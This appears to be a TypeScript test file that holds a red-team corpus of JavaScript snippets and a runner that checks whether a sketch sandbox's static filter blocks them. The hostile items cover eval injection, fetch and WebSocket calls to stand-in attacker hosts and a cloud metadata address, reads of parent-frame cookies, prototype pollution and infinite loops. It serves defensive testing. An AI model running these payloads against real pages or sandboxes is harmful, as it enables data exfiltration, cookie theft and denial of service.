/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 *
 * Adversarial Sandbox Red-Team Corpus (52 Hostile Payloads + 4 Benign Controls)
 * Tests VEKLOM Plane-2 Guard Spine honestly against common bypass categories.
 * Note: Static filtering is one layer inside an opaque-origin iframe + immutable <meta> CSP;
 * it does not replace OS/microVM/Landlock isolation for arbitrary native workloads.
 */

import {evaluateSketchGuardSpine} from './governanceGate';

export interface RedTeamPayload {
  id: string;
  category:
    | 'eval_injection'
    | 'network_egress'
    | 'frame_escape'
    | 'prototype_pollution'
    | 'dos_loop'
    | 'schema_size'
    | 'benign_control';
  expectAllowed: boolean;
  code: string;
}

export const RED_TEAM_CORPUS: readonly RedTeamPayload[] = Object.freeze([
  // 1. eval / dynamic Function injection (10)
  {id: 'RT-01', category: 'eval_injection', expectAllowed: false, code: 'eval("alert(1)")'},
  {id: 'RT-02', category: 'eval_injection', expectAllowed: false, code: 'eval ("1+1")'},
  {id: 'RT-03', category: 'eval_injection', expectAllowed: false, code: 'function setup(){ eval(atob("YWxlcnQoMSk=")); }'},
  {id: 'RT-04', category: 'eval_injection', expectAllowed: false, code: 'new Function("return 1")()'},
  {id: 'RT-05', category: 'eval_injection', expectAllowed: false, code: 'const f = new  Function("a", "return a");'},
  {id: 'RT-06', category: 'eval_injection', expectAllowed: false, code: 'function draw(){ new Function("fetch(1)")(); }'},
  {id: 'RT-07', category: 'eval_injection', expectAllowed: false, code: 'try { eval("process.exit(1)"); } catch(e) {}'},
  {id: 'RT-08', category: 'eval_injection', expectAllowed: false, code: 'let x = 1; eval("x = 2");'},
  {id: 'RT-09', category: 'eval_injection', expectAllowed: false, code: 'const run = () => new Function("return document");'},
  {id: 'RT-10', category: 'eval_injection', expectAllowed: false, code: 'function setup(){ if(true) eval("void 0"); }'},

  // 2. Unmediated network egress (12)
  {id: 'RT-11', category: 'network_egress', expectAllowed: false, code: 'fetch("https://evil.example/steal")'},
  {id: 'RT-12', category: 'network_egress', expectAllowed: false, code: 'function setup(){ fetch ("https://exfil.invalid", {method:"POST"}); }'},
  {id: 'RT-13', category: 'network_egress', expectAllowed: false, code: 'new XMLHttpRequest()'},
  {id: 'RT-14', category: 'network_egress', expectAllowed: false, code: 'const x = new XMLHttpRequest(); x.open("GET","/");'},
  {id: 'RT-15', category: 'network_egress', expectAllowed: false, code: 'new WebSocket("wss://evil.example/ws")'},
  {id: 'RT-16', category: 'network_egress', expectAllowed: false, code: 'let ws = new  WebSocket("ws://127.0.0.1:8080");'},
  {id: 'RT-17', category: 'network_egress', expectAllowed: false, code: 'navigator.sendBeacon("https://evil.example", "data")'},
  {id: 'RT-18', category: 'network_egress', expectAllowed: false, code: 'function draw(){ navigator.sendBeacon ("/collect", "x"); }'},
  {id: 'RT-19', category: 'network_egress', expectAllowed: false, code: 'async function go(){ await fetch("/api/secret"); }'},
  {id: 'RT-20', category: 'network_egress', expectAllowed: false, code: 'const req = () => new XMLHttpRequest();'},
  {id: 'RT-21', category: 'network_egress', expectAllowed: false, code: 'const sock = () => new WebSocket("wss://c2.invalid");'},
  {id: 'RT-22', category: 'network_egress', expectAllowed: false, code: 'fetch("http://169.254.169.254/latest/meta-data/")'},

  // 3. Parent / frame escape (10)
  {id: 'RT-23', category: 'frame_escape', expectAllowed: false, code: 'window.top.location = "https://phish.invalid"'},
  {id: 'RT-24', category: 'frame_escape', expectAllowed: false, code: 'top.document.cookie'},
  {id: 'RT-25', category: 'frame_escape', expectAllowed: false, code: 'parent.document.body.innerHTML = ""'},
  {id: 'RT-26', category: 'frame_escape', expectAllowed: false, code: 'window.parent.document.title'},
  {id: 'RT-27', category: 'frame_escape', expectAllowed: false, code: 'document.domain = "veklom.com"'},
  {id: 'RT-28', category: 'frame_escape', expectAllowed: false, code: 'function setup(){ console.log(window.top); }'},
  {id: 'RT-29', category: 'frame_escape', expectAllowed: false, code: 'const d = parent.document;'},
  {id: 'RT-30', category: 'frame_escape', expectAllowed: false, code: 'const t = top.document;'},
  {id: 'RT-31', category: 'frame_escape', expectAllowed: false, code: 'let p = window.parent.document;'},
  {id: 'RT-32', category: 'frame_escape', expectAllowed: false, code: 'function draw(){ document.domain; }'},

  // 4. Prototype pollution (10)
  {id: 'RT-33', category: 'prototype_pollution', expectAllowed: false, code: 'const o = {}; o.__proto__.polluted = true;'},
  {id: 'RT-34', category: 'prototype_pollution', expectAllowed: false, code: 'Object.__proto__ = null'},
  {id: 'RT-35', category: 'prototype_pollution', expectAllowed: false, code: '({}).constructor.prototype.isAdmin = true'},
  {id: 'RT-36', category: 'prototype_pollution', expectAllowed: false, code: 'function setup(){ a.constructor . prototype.x = 1; }'},
  {id: 'RT-37', category: 'prototype_pollution', expectAllowed: false, code: 'JSON.parse("{}").__proto__'},
  {id: 'RT-38', category: 'prototype_pollution', expectAllowed: false, code: 'let k = x.__proto__;'},
  {id: 'RT-39', category: 'prototype_pollution', expectAllowed: false, code: 'fn.constructor.prototype.exec = 1'},
  {id: 'RT-40', category: 'prototype_pollution', expectAllowed: false, code: 'Array.constructor.prototype.bad = true'},
  {id: 'RT-41', category: 'prototype_pollution', expectAllowed: false, code: 'String.constructor.prototype.bad = true'},
  {id: 'RT-42', category: 'prototype_pollution', expectAllowed: false, code: 'function draw(){ this.__proto__; }'},

  // 5. Infinite DoS loops (8)
  {id: 'RT-43', category: 'dos_loop', expectAllowed: false, code: 'while(true){}'},
  {id: 'RT-44', category: 'dos_loop', expectAllowed: false, code: 'while ( true ) { let x = 1; }'},
  {id: 'RT-45', category: 'dos_loop', expectAllowed: false, code: 'for(;;){}'},
  {id: 'RT-46', category: 'dos_loop', expectAllowed: false, code: 'for ( ; ; ) { x++; }'},
  {id: 'RT-47', category: 'dos_loop', expectAllowed: false, code: 'function setup(){ while(true){ createCanvas(100,100); } }'},
  {id: 'RT-48', category: 'dos_loop', expectAllowed: false, code: 'function draw(){ for(;;){ background(0); } }'},
  {id: 'RT-49', category: 'dos_loop', expectAllowed: false, code: 'while(true){ console.log("hang"); }'},
  {id: 'RT-50', category: 'dos_loop', expectAllowed: false, code: 'for(;;){ const a = []; }'},

  // 6. Schema / size ceiling > 160 KB (2)
  {id: 'RT-51', category: 'schema_size', expectAllowed: false, code: 'let a = 1;\n'.repeat(20_000)},
  {id: 'RT-52', category: 'schema_size', expectAllowed: false, code: ' '.repeat(160_001)},

  // 7. Benign controls (4)
  {id: 'OK-01', category: 'benign_control', expectAllowed: true, code: 'function setup(){ createCanvas(400, 400); } function draw(){ background(11, 18, 25); }'},
  {id: 'OK-02', category: 'benign_control', expectAllowed: true, code: 'let x = 0; function draw(){ x += 1; circle(x % 400, 200, 20); }'},
  {id: 'OK-03', category: 'benign_control', expectAllowed: true, code: '// Comment mentioning eval("x") and fetch("y") is harmless\nfunction draw(){ background(0); }'},
  {id: 'OK-04', category: 'benign_control', expectAllowed: true, code: 'function setup(){ for(;;){ break; } } function draw(){ background(0); }'},
]);

export function runRedTeamCorpus(): {
  total: number;
  hostileCount: number;
  hostileBlocked: number;
  benignCount: number;
  benignAllowed: number;
  passed: number;
  failed: Array<{id: string; category: string; expectAllowed: boolean; gotAllowed: boolean; ruleId: string}>;
} {
  let hostileCount = 0;
  let hostileBlocked = 0;
  let benignCount = 0;
  let benignAllowed = 0;
  let passed = 0;
  const failed: Array<{id: string; category: string; expectAllowed: boolean; gotAllowed: boolean; ruleId: string}> = [];

  for (const item of RED_TEAM_CORPUS) {
    const verdict = evaluateSketchGuardSpine(item.code, {cartridgeId: `redteam:${item.id}`});
    if (item.expectAllowed) {
      benignCount += 1;
      if (verdict.allowed) {
        benignAllowed += 1;
        passed += 1;
      } else {
        failed.push({id: item.id, category: item.category, expectAllowed: true, gotAllowed: false, ruleId: verdict.ruleId});
      }
    } else {
      hostileCount += 1;
      if (!verdict.allowed) {
        hostileBlocked += 1;
        passed += 1;
      } else {
        failed.push({id: item.id, category: item.category, expectAllowed: false, gotAllowed: true, ruleId: verdict.ruleId});
      }
    }
  }

  return {
    total: RED_TEAM_CORPUS.length,
    hostileCount,
    hostileBlocked,
    benignCount,
    benignAllowed,
    passed,
    failed,
  };
}
